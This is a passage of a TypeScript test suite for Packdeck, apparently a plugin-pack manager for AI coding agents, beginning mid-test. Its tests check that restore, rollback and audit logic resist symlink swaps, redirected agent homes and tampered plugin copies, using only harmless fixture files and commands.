  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
        fs.rmSync(copy, { recursive: true, force: true });
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "agents", "release-manager.md");
        fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
      }
      return success;
    },
  };
  const first = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = first.add(kit);
  first.createProfile("Work");
  first.addToProfile("Work", pack.id);
  first.on("Work");
  const commandsOff = (agyOpensCheckedHome: boolean) => openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: false, agyOpensCheckedHome }).restore();
  const elsewhere = commandsOff(false);
  assert.ok(elsewhere.some((line) => line.includes("gives no install command")), elsewhere.join("\n"));
  assert.ok(!elsewhere.some((line) => line.includes("agy plugin install") || line.includes("reinstall the plugin there")), elsewhere.join("\n"));
  const same = commandsOff(true);
  assert.ok(same.some((line) => line.includes("agy plugin install")), same.join("\n"));
});

// What the copy holds after the install, who it is recorded as and the stamp the advice relies on come from one look:
// a copy that changes between the two stamps taken around them is not counted as Packdeck's.
test("restore does not record or advise on a copy that changes while it is checked after its install", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.writeFileSync(path.join(kit, "agents", "release-manager.md"), releaseAgent);
  const homes = defaultHomes(root);
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  let restoring = false;
  let installed = false;
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        fs.rmSync(copy, { recursive: true, force: true });
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "agents", "release-manager.md");
        fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
        if (restoring) installed = true;
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const recorded = () => JSON.stringify(JSON.parse(fs.readFileSync(path.join(homes.packdeck, "state.json"), "utf8")).antigravityCopies ?? {});
  const before = recorded();
  const lstat = fs.lstatSync;
  let stamps = 0;
  fs.lstatSync = ((file: fs.PathLike, ...rest: unknown[]) => {
    if (installed && path.resolve(String(file)) === path.resolve(copy) && (new Error().stack ?? "").includes("copyStamp")) {
      stamps += 1;
      if (stamps === 2) fs.writeFileSync(path.join(copy, "extra.txt"), "x\n");
    }
    return (lstat as (...args: unknown[]) => unknown)(file, ...rest);
  }) as typeof fs.lstatSync;
  restoring = true;
  let lines: string[] = [];
  try {
    lines = engine.restore();
  } finally {
    fs.lstatSync = lstat;
  }
  assert.ok(stamps >= 2, "the copy was stamped twice after the install");
  assert.ok(lines.some((line) => line.includes("changed or could not be listed whole while it was checked after its install")), lines.join("\n"));
  assert.ok(!lines.some((line) => line.includes("reinstall the plugin there")), lines.join("\n"));
  assert.equal(recorded(), before);
});

// The chunked copy writes the file whole, takes its digest from the bytes it wrote, and past the verification limit
// still copies the file but gives it a digest no real file has.
test("a companion file is copied whole with the digest of what was written, and refused over the limit", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const from = path.join(root, "from.md");
  const bytes = Buffer.alloc((1 << 16) * 2 + 7, "ab");
  fs.writeFileSync(from, bytes);
  const budget = { bytes: 0 };
  assert.equal(copyDigest(from, path.join(root, "one.md"), budget), createHash("sha256").update(bytes).digest("hex"));
  assert.ok(fs.readFileSync(path.join(root, "one.md")).equals(bytes));
  assert.equal(budget.bytes, bytes.length);
  assert.throws(() => copyDigest(root, path.join(root, "dir.md"), { bytes: 0 }), /not a plain file/);
  if (process.platform !== "win32") {
    fs.chmodSync(from, 0o750);
    copyDigest(from, path.join(root, "mode.md"), { bytes: 0 });
    assert.equal(fs.statSync(path.join(root, "mode.md")).mode & 0o7777, 0o750);
    // A name that becomes a link between the look and the open is refused at the open, and nothing is written.
    const other = path.join(root, "other.md");
    fs.writeFileSync(other, "other\n");
    const lstat = fs.lstatSync;
    let swapped = false;
    fs.lstatSync = ((file: fs.PathLike, ...rest: unknown[]) => {
      const answer = (lstat as (...args: unknown[]) => unknown)(file, ...rest);
      if (!swapped && String(file) === from) {
        swapped = true;
        fs.rmSync(from);
        fs.symlinkSync(other, from);
      }
      return answer;
    }) as typeof fs.lstatSync;
    try {
      // ELOOP comes from the open itself, not from the identity check after it.
      assert.throws(() => copyDigest(from, path.join(root, "swapped.md"), { bytes: 0 }), (error: NodeJS.ErrnoException) => error.code === "ELOOP");
    } finally {
      fs.lstatSync = lstat;
    }
    assert.ok(swapped && !fs.existsSync(path.join(root, "swapped.md")));
    fs.rmSync(from);
    fs.writeFileSync(from, bytes);
    // A different plain file under the name by the time it is opened passes the open and is refused by the identity check.
    let replaced = false;
    fs.lstatSync = ((file: fs.PathLike, ...rest: unknown[]) => {
      const answer = (lstat as (...args: unknown[]) => unknown)(file, ...rest);
      if (!replaced && String(file) === from) {
        replaced = true;
        // Made before the old file goes, so the two cannot share an inode number.
        fs.writeFileSync(`${from}.new`, "replacement\n");
        fs.renameSync(`${from}.new`, from);
      }
      return answer;
    }) as typeof fs.lstatSync;
    try {
      assert.throws(() => copyDigest(from, path.join(root, "replaced.md"), { bytes: 0 }), /changed while it was opened/);
    } finally {
      fs.lstatSync = lstat;
    }
    assert.ok(replaced && !fs.existsSync(path.join(root, "replaced.md")));
    fs.rmSync(from);
    fs.writeFileSync(from, bytes);
  }
  const full = { bytes: SOURCE_LIMITS.bytes - 3 };
  const exact = { sum: "", len: 0 };
  assert.equal(copyDigest(from, path.join(root, "two.md"), full, undefined, exact), "over the verification limit");
  assert.ok(fs.readFileSync(path.join(root, "two.md")).equals(bytes));
  // The staging record is the file's real digest and length even past the audit's limit, so a valid large companion set is verifiable.
  assert.deepEqual(exact, { sum: createHash("sha256").update(bytes).digest("hex"), len: bytes.length });
});

// A copy with a row restore could not read is named factually, so its readable rows are not told to be removed on
// their own strength.
test("restore does not tell anyone to remove a copy that has a row it could not read", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.writeFileSync(path.join(kit, "agents", "release-manager.md"), releaseAgent);
  const homes = defaultHomes(root);
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
        fs.rmSync(copy, { recursive: true, force: true });
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "agents", "release-manager.md");
        fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  // Edited after the install, so it is no longer the copy Packdeck installed and restore verifies no replacement for it.
  // The only row that cannot be read is below a second folder called plugins, a skill's own name, so it belongs to the copy
  // and not to the nearest plugins folder on its path.
  const nested = path.join(homes.gemini, "plugins", "pd-work", "skills", "plugins");
  fs.mkdirSync(nested, { recursive: true });
  fs.writeFileSync(path.join(nested, "SKILL.md"), "---\nname: plugins\ndescription: x\nhooks:\n  Stop: [{ hooks: [{ type: command, command: \"node ok.js\" }] }]\n---\n");
  const lines = engine.restore();
  const all = lines.join("\n");
  assert.ok(lines.some((line) => line.includes("could not be checked, so Packdeck does not know what it holds")), all);
  assert.ok(lines.some((line) => line.includes("release-manager.md")), all);
  assert.ok(!lines.some((line) => line.includes("remove it to take it out") || line.includes("remove that copy") || line.includes("reinstall the plugin there")), all);
});

// Without the agent command, restore tells you to install the plugin itself, and says so only after its last check of
// that plugin and of the Antigravity home, not when it first finds the copy.
test("restore advises installing the plugin only while the plugin is still the clean one at the end", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.writeFileSync(path.join(kit, "agents", "release-manager.md"), "---\nname: release-manager\ndescription: Prepares a release.\nmcpServers: [\"github\"]\n---\n\nYou prepare releases.\n");
  const homes = defaultHomes(root);
  let tamper = true;
  let unreadable = false;
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
        fs.rmSync(copy, { recursive: true, force: true });
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "agents", "release-manager.md");
        if (tamper) fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
        if (unreadable) fs.writeFileSync(path.join(copy, "hooks.json"), "{ not json");
      }
      return success;
    },
  };
  const installer = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = installer.add(kit);
  installer.createProfile("Work");
  installer.addToProfile("Work", pack.id);
  installer.on("Work");
  tamper = false;
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  const published = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const advised = (lines: string[]) => lines.some((line) => line.includes(`run agy plugin install ${published} to replace it`));
  const inside = (file: string, folder: string) => file === path.resolve(folder) || file.startsWith(path.resolve(folder) + path.sep);
  const opendir = fs.opendirSync;
  // The audit's listings of the copy are counted apart from the stamps restore takes of it, so a change can be placed
  // after the last thing the audit read and before the stamp that decides the advice.
  const stamping = () => (new Error().stack ?? "").includes("copyStamp");
  let listings = 0;
  let swapAt = -1;
  let fired = false;
  fs.opendirSync = ((file: fs.PathLike, ...rest: unknown[]) => {
    if (inside(path.resolve(String(file)), copy) && !stamping()) {
      if (listings === swapAt && !fired) {
        fired = true;
        fs.renameSync(homes.gemini, `${homes.gemini}-moved`);
        fs.symlinkSync(`${homes.gemini}-moved`, homes.gemini, "junction");
      }
      listings += 1;
    }
    return (opendir as (...args: unknown[]) => fs.Dir)(file, ...rest);
  }) as typeof fs.opendirSync;
  let lines: string[];
  try {
    lines = engine.restore();
  } finally {
    fs.opendirSync = opendir;
  }
  assert.ok(advised(lines), lines.join("\n"));
  assert.ok(listings > 2, `${listings}`);

  // The same restore with something changed at that last listing, which follows everything the audit read: with the home
  // made a link, the copy gone, or a file in it edited with the home unchanged, the advice is withdrawn, since the copy
  // is no longer the one checked and the audit found no part to replace in it.
  const last = listings - 1;
  for (const change of [
    () => {
      fs.renameSync(homes.gemini, `${homes.gemini}-moved`);
      fs.symlinkSync(`${homes.gemini}-moved`, homes.gemini, "junction");
    },
    () => fs.rmSync(copy, { recursive: true, force: true }),
    // The plugin replaced by a folder with the very same files is still a different folder than the one that was read.
    () => {
      fs.renameSync(published, `${published}-old`);
      fs.cpSync(`${published}-old`, published, { recursive: true });
      fs.rmSync(`${published}-old`, { recursive: true, force: true });
    },
    () => {
      const file = path.join(copy, "agents", "release-manager.md");
      fs.writeFileSync(file, fs.readFileSync(file, "utf8").replace('"other"', '"after"'));
    },
  ]) {
    tamper = true;
    installer.on("Work");
    tamper = false;
    listings = 0;
    fired = false;
    swapAt = last;
    fs.opendirSync = ((file: fs.PathLike, ...rest: unknown[]) => {
      if (inside(path.resolve(String(file)), copy) && !stamping()) {
        if (listings === swapAt && !fired) {
          fired = true;
          change();
        }
        listings += 1;
      }
      return (opendir as (...args: unknown[]) => fs.Dir)(file, ...rest);
    }) as typeof fs.opendirSync;
    try {
      lines = engine.restore();
    } finally {
      fs.opendirSync = opendir;
      if (fs.lstatSync(homes.gemini).isSymbolicLink()) {
        fs.rmSync(homes.gemini, { recursive: false, force: true });
        fs.renameSync(`${homes.gemini}-moved`, homes.gemini);
      }
    }
    assert.ok(fired, `the change came at the audit's last listing: ${listings} of ${swapAt + 1}`);
    assert.ok(!advised(lines), lines.join("\n"));
    assert.ok(!lines.some((line) => line.includes("reinstall the plugin there")), lines.join("\n"));
  }

  // A copy holding a part Packdeck can read beside one it cannot is not told to be reinstalled: the unreadable one may
  // be anything, so the advice is for no copy that holds a row the audit could not check.
  tamper = true;
  unreadable = true;
  fs.rmSync(copy, { recursive: true, force: true });
  installer.on("Work");
  tamper = false;
  unreadable = false;
  lines = engine.restore();
  assert.ok(!advised(lines), lines.join("\n"));
  assert.ok(lines.some((line) => line.includes("could not be checked, so Packdeck does not know what it holds")), lines.join("\n"));
  assert.ok(!lines.some((line) => line.includes("reinstall the plugin there")), lines.join("\n"));
});

// Restore says only that a location it could not check was not checked, and gives removal advice for a plugin copy only.
test("restore names a location it could not check without telling you to remove it", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const elsewhere = path.join(root, "elsewhere");
  fs.mkdirSync(elsewhere, { recursive: true });
  fs.mkdirSync(homes.gemini, { recursive: true });
  fs.symlinkSync(elsewhere, path.join(homes.gemini, "plugins"), "junction");
  const lines = engine.restore();
  const where = path.join(homes.gemini, "plugins");
  const named = lines.filter((item) => item.includes(where));
  const all = lines.join(String.fromCharCode(10));
  assert.ok(named.some((item) => item.endsWith("could not be checked, so Packdeck does not know what it holds")), all);
  assert.ok(!lines.some((item) => item.includes("remove it to take it out") || item.includes("remove that copy")), all);
});

// A runnable tool server whose name begins with "reference " is still told apart from a named reference: it is reported
// as missing a yes, and a copy's reference is excused only in the file the plugin keeps it in.
test("the copy audit tells a runnable server named like a reference from a reference", () => {
  const entry = { mcpServers: { "reference x": { command: "node", args: ["x.js"] } } };
  const copy = readPayload(filesSource(new Map([[".mcp.json", Buffer.from(JSON.stringify(entry))]])));
  const none = { declarations: [], files: new Map<string, string>(), unreadable: [] };
  assert.deepEqual(unexpectedPayload(copy, none, true).map((item) => item.what), ["tool server reference x without a current yes"]);
  const at = (file: string) => readPayload(filesSource(new Map([[file, Buffer.from('---\nmcpServers: ["github"]\n---\nx\n')]])));
  const kept = at("agents/a.md");
  assert.deepEqual(unexpectedPayload(at("agents/a.md"), kept, true), []);
  assert.deepEqual(unexpectedPayload(at("agents/b.md"), kept, true).map((item) => item.file), ["agents/b.md"]);
});

// A tool server that runs a script of the pack directly is written with the script's interpreter before the script, so
// its written arguments are longer than its source's. The most the source may list is still written, read back from the
// plugin and found whole by the audit, while one more argument in the source is refused.
test("an approved direct-script tool server with the most arguments the source allows is written whole and read back by the audit", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  // The interpreter the first line names by its own path: a Windows program on Windows, which reads no first line, and
  // the account's sh elsewhere.
  const shell = process.platform === "win32" ? path.join(root, "sh.exe") : spawnSync("sh", ["-c", "command -v sh"], { encoding: "utf8" }).stdout.trim();
  if (process.platform === "win32") fs.copyFileSync(path.join(process.env.SystemRoot ?? "C:\Windows", "System32", "whoami.exe"), shell);
  const open = (count: number) => {
    const source = path.join(root, `toolkit-${count}`);
    fs.cpSync(toolkit, source, { recursive: true });
    fs.writeFileSync(path.join(source, "servers", "inert.sh"), `#!${shell.replaceAll("\\", "/")} -e\nexit 0\n`, { mode: 0o755 });
    fs.writeFileSync(path.join(source, ".mcp.json"), JSON.stringify({ mcpServers: { inert: { command: "${CLAUDE_PLUGIN_ROOT}/servers/inert.sh", args: Array.from({ length: count }, (_, index) => `a${index}`) } } }));
    const homes = defaultHomes(path.join(root, `homes-${count}`));
    const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
    const pack = engine.add(source);
    engine.createProfile("Work");
    engine.addToProfile("Work", pack.id);
    const inert = () => (engine.parts() as (Part & { id: string; hash: string; runWith?: string[] })[]).find((part) => part.label === "tool server inert")!;
    return { homes, engine, inert };
  };
  assert.match(open(1025).inert().refused ?? "", /more than Packdeck reads/);

  const { homes, engine, inert } = open(1024);
  engine.on("Work");
  assert.equal(inert().refused, undefined);
  // Windows reads no first line, so the interpreter and its option are written before the script there; on macOS and
  // Linux an absolute first line is left to the system and nothing is added.
  const added = process.platform === "win32" ? 2 : 0;
  const [interpreter, ...options] = inert().runWith ?? [];
  if (added > 0) assert.deepEqual(options, ["-e"]);
  engine.allowPart(inert().id, inert().hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const written = JSON.parse(fs.readFileSync(path.join(plugin, ".mcp.json"), "utf8")).mcpServers.inert as { command: string; args: string[] };
  // The written command is the interpreter; its list is the option, the script, then the source's own arguments.
  assert.equal(written.args.length, 1024 + added);
  if (added > 0) {
    assert.equal(written.args[0], "-e");
    assert.equal(written.command, interpreter);
    assert.match(written.args[1], /inert\.sh$/);
  } else {
    // The script itself is the command, so the account's system reads its first line.
    assert.match(written.command, /servers\/inert\.sh$/);
  }
  assert.deepEqual(written.args.slice(added), Array.from({ length: 1024 }, (_, index) => `a${index}`));
  const copy = readPayload(folderSource(plugin));
  assert.deepEqual(copy.unreadable, []);
  // Codex gives a server no plugin root, so it is written there only when an interpreter, not the script, is the command.
  const files = process.platform === "win32" ? [".mcp.json", "codex-mcp.json", "mcp_config.json"] : [".mcp.json", "mcp_config.json"];
  assert.deepEqual(copy.declarations.filter((item) => item.name === "tool server inert").map((item) => item.file).sort(), files);
});

// A removal has already happened when the agents' copies are checked, so a check that fails is named beside it
// rather than reported as a removal that failed.
test("a pack is removed and its yes forgotten even when the agents' copies cannot be checked", (t) => {
  const { homes, engine, pack, byLabel } = setup(t);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const notes = byLabel("tool server notes");
  engine.allowPart(notes.id, notes.hash);
  engine.removeFromProfile("Work", pack.id);
  fs.writeFileSync(path.join(homes.packdeck, "state.json"), "{ not json");
  const effects = engine.removePack(pack.id);
  assert.equal(effects.length, 1);
  assert.ok(effects[0].startsWith("the agents' copies could not be checked: "), effects[0]);
  assert.deepEqual(engine.list().packs, []);
  assert.ok(!fs.existsSync(path.join(homes.packdeck, "library", pack.id)));
  assert.ok(!fs.readFileSync(path.join(homes.packdeck, "approvals.json"), "utf8").includes(notes.id));
});

// The engine allows writes under each agent home as it is spelled; restore writes the place a switch through that
// spelling recorded, so a home that is a link to another folder is restored under the same allowed homes.
test("restore under the homes the engine allows puts back a settings file switched through a home link", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(path.join(root, "user"));
  const real = path.join(root, "elsewhere", "gemini");
  fs.mkdirSync(real, { recursive: true });
  const original = `${JSON.stringify({ theme: "light" }, null, 2)}\n`;
  fs.writeFileSync(path.join(real, "config.json"), original);
  fs.mkdirSync(path.dirname(homes.gemini), { recursive: true });
  fs.symlinkSync(real, homes.gemini, "junction");
  const allowRoots = [homes.packdeck, homes.claude, homes.codex, homes.gemini, homes.grok];
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots, registerWithCli: false });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(real, "config.json"), "utf8")).plugins["pd-work"], { enabled: true });
  engine.restore();
  assert.equal(fs.readFileSync(path.join(real, "config.json"), "utf8"), original);
});

// A settings file's record belongs to the place it was made for: a folder later replaced by a link to another settings
// folder lends that folder none of its record, so each is restored to what it held before Packdeck.
test("a settings folder replaced by a link lends its record to no other settings file", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const other = path.join(root, "other-gemini");
  const first = `${JSON.stringify({ theme: "light" }, null, 2)}\n`;
  const second = `${JSON.stringify({ theme: "dark", plugins: { "pd-work": { enabled: false } } }, null, 2)}\n`;
  for (const [folder, text] of [[homes.gemini, first], [other, second]]) {
    fs.mkdirSync(folder, { recursive: true });
    fs.writeFileSync(path.join(folder, "config.json"), text);
  }
  const open = (gemini: string) => openEngine({ home: homes.packdeck, homes: { ...homes, gemini }, allowRoots: [root], registerWithCli: false });
  const pack = open(homes.gemini).add(toolkit);
  open(homes.gemini).createProfile("Work");
  open(homes.gemini).addToProfile("Work", pack.id);
  open(homes.gemini).on("Work");
  const moved = path.join(root, "gemini-moved");
  fs.renameSync(homes.gemini, moved);
  fs.symlinkSync(other, homes.gemini, "junction");
  open(other).on("Work");
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(other, "config.json"), "utf8")).plugins["pd-work"], { enabled: true });
  open(other).restore();
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(other, "config.json"), "utf8")), JSON.parse(second));
});

// A settings file replaced by a link after Packdeck wrote it leads elsewhere: restore writes nothing through it.
test("restore writes nothing through a settings file that became a link", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  fs.mkdirSync(homes.gemini, { recursive: true });
  const settings = path.join(homes.gemini, "config.json");
  fs.writeFileSync(settings, `${JSON.stringify({ theme: "light" }, null, 2)}\n`);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: false });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const outside = path.join(root, "outside.json");
  const kept = fs.readFileSync(settings, "utf8");
  fs.writeFileSync(outside, kept);
  fs.renameSync(settings, path.join(root, "config-moved.json"));
  try {
    fs.symlinkSync(outside, settings, "file");
  } catch (error) {
    if ((error as NodeJS.ErrnoException).code === "EPERM") return t.skip("this account cannot make file links");
    throw error;
  }
  const notices = engine.restore();
  assert.equal(fs.readFileSync(outside, "utf8"), kept);
  assert.ok(notices.some((line) => line.endsWith("is no longer where Packdeck wrote it, so Packdeck restored nothing there; put it back and run restore again")), notices.join("\n"));
});

// The place a settings write was read from is the place it writes, checked again after the work just before it.
test("a settings write stops when its home is pointed at another folder just before it", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const text = `${JSON.stringify({ theme: "light" }, null, 2)}\n`;
  const other = path.join(root, "other-gemini");
  for (const folder of [homes.gemini, other]) {
    fs.mkdirSync(folder, { recursive: true });
    fs.writeFileSync(path.join(folder, "config.json"), text);
  }
  const settings = path.join(homes.gemini, "config.json");
  const engine = openEngine({
    home: homes.packdeck,
    homes,
    allowRoots: [root],
    registerWithCli: false,
    beforeWrite: (file) => {
      if (path.resolve(file) !== path.resolve(settings)) return;
      fs.renameSync(homes.gemini, path.join(root, "gemini-moved"));
      fs.symlinkSync(other, homes.gemini, "junction");
    },
  });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  assert.throws(() => engine.on("Work"), /config\.json is no longer at /);
  assert.equal(fs.readFileSync(path.join(other, "config.json"), "utf8"), text);
});

// Undoing a write checks the written place first, so a home pointed at another folder holding the same bytes is left
// as it is.
test("a rollback writes nothing to a folder its settings home was pointed at after the write", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  fs.mkdirSync(homes.gemini, { recursive: true });
  const settings = path.join(homes.gemini, "config.json");
  fs.writeFileSync(settings, `${JSON.stringify({ theme: "light" }, null, 2)}\n`);
  const other = path.join(root, "other-gemini");
  let written = "";
  let armed = false;
  const engine = openEngine({
    home: homes.packdeck,
    homes,
    allowRoots: [root],
    registerWithCli: false,
    beforeWrite: (file) => {
      if (!armed || path.resolve(file) !== path.resolve(path.join(homes.gemini, "skills.json"))) return;
      written = fs.readFileSync(settings, "utf8");
      fs.mkdirSync(other);
      fs.writeFileSync(path.join(other, "config.json"), written);
      fs.renameSync(homes.gemini, path.join(root, "gemini-moved"));
      fs.symlinkSync(other, homes.gemini, "junction");
      throw new Error("stopped after the Antigravity settings write");
    },
  });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  // A saved Antigravity skill switch makes the rewrite write skills.json after config.json, the later write stopped here.
  engine.skillSwitch("review-pr", false, pack.id);
  armed = true;
  assert.throws(() => engine.on("Work"), /could not be fully rolled back.*config\.json is no longer at /s);
  assert.equal(fs.readFileSync(path.join(other, "config.json"), "utf8"), written);
});

// An agent home not made yet is recorded as the place it turns out to be once made, and the audit walks the recorded
// place rather than the spelling now in use.
test("the audit walks the place an agent home was made in, not its spelling through a link pointed elsewhere later", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const [first, second] = [path.join(root, "first"), path.join(root, "second")];
  for (const folder of [first, second]) fs.mkdirSync(folder);
  const link = path.join(root, "agents");
  fs.symlinkSync(first, link, "junction");
  const gemini = path.join(link, "gemini");
  const engine = openEngine({ home: homes.packdeck, homes: { ...homes, gemini }, allowRoots: [root], registerWithCli: false });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  engine.restore();
  const copy = path.join(fs.realpathSync.native(first), "gemini", "plugins", "pd-work");
  fs.mkdirSync(copy, { recursive: true });
  fs.writeFileSync(path.join(copy, "mcp_config.json"), JSON.stringify({ mcpServers: { stray: { command: "node", args: ["stray.js"] } } }));
  // While the link still leads to the home, the copy in it is read, not only named as reached through a link.
  assert.ok(engine.restore().some((line) => line.includes(path.join(copy, "mcp_config.json"))));
  fs.unlinkSync(link);
  fs.symlinkSync(second, link, "junction");
  const notices = engine.restore();
  assert.ok(notices.some((line) => line.includes(path.join(copy, "mcp_config.json"))), notices.join("\n"));
});

// A missing place counts as nothing there only when the folders above it, up to one that is there, are plain.
test("a place below a link that leads nowhere is not counted as missing", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const gone = path.join(root, "gone");
  fs.mkdirSync(gone);
  fs.symlinkSync(gone, path.join(root, "dangling"), "junction");
  fs.rmdirSync(gone);
  const home = path.join(root, "dangling", "gemini");
  assert.equal(missingPlainly(path.join(home, "plugins", "pd-work"), path.join(home, "plugins")), false);
  const plain = path.join(root, "plain", "gemini");
  assert.equal(missingPlainly(path.join(plain, "plugins", "pd-work"), path.join(plain, "plugins")), true);
});

// A settings file still where Packdeck wrote it, in a home the library is not opened with now, is named with the home
// restore needs, and restore through that home puts it back.
test("restore names the agent home it needs for a settings file outside the homes it uses now", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(path.join(root, "user"));
  const [first, second] = [path.join(root, "gemini-first"), path.join(root, "gemini-second")];
  const original = `${JSON.stringify({ theme: "light" }, null, 2)}\n`;
  fs.mkdirSync(first, { recursive: true });
  fs.writeFileSync(path.join(first, "config.json"), original);
  const open = (gemini: string) => {
    const opened = { ...homes, gemini };
    return openEngine({ home: homes.packdeck, homes: opened, allowRoots: [opened.packdeck, opened.claude, opened.codex, opened.gemini, opened.grok], registerWithCli: false });
  };
  const pack = open(first).add(toolkit);
  open(first).createProfile("Work");
  open(first).addToProfile("Work", pack.id);
  open(first).on("Work");
  const written = fs.readFileSync(path.join(first, "config.json"), "utf8");
  const place = path.join(fs.realpathSync.native(first), "config.json");
  const notices = open(second).restore();
  assert.equal(fs.readFileSync(path.join(first, "config.json"), "utf8"), written);
  assert.ok(notices.includes(`${place} is not in an agent home Packdeck uses now, so Packdeck restored nothing there; run restore again with ${fs.realpathSync.native(first)} set as that agent's home`), notices.join("\n"));
  open(first).restore();
  assert.equal(fs.readFileSync(path.join(first, "config.json"), "utf8"), original);
});

// Restore is how every yes is taken back: a settings file it cannot reach, behind a link that leads nowhere, is named
// and kept for later, while the yeses and generated parts are still taken back.
test("restore takes every yes back when a settings file sits behind a link that leads nowhere", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  assert.ok(loadApprovals(homes.packdeck).length > 0);
  const gone = path.join(path.dirname(homes.gemini), "gemini-gone");
  fs.renameSync(homes.gemini, gone);
  fs.symlinkSync(gone, homes.gemini, "junction");
  fs.renameSync(gone, `${gone}-moved`);
  const notices = engine.restore();
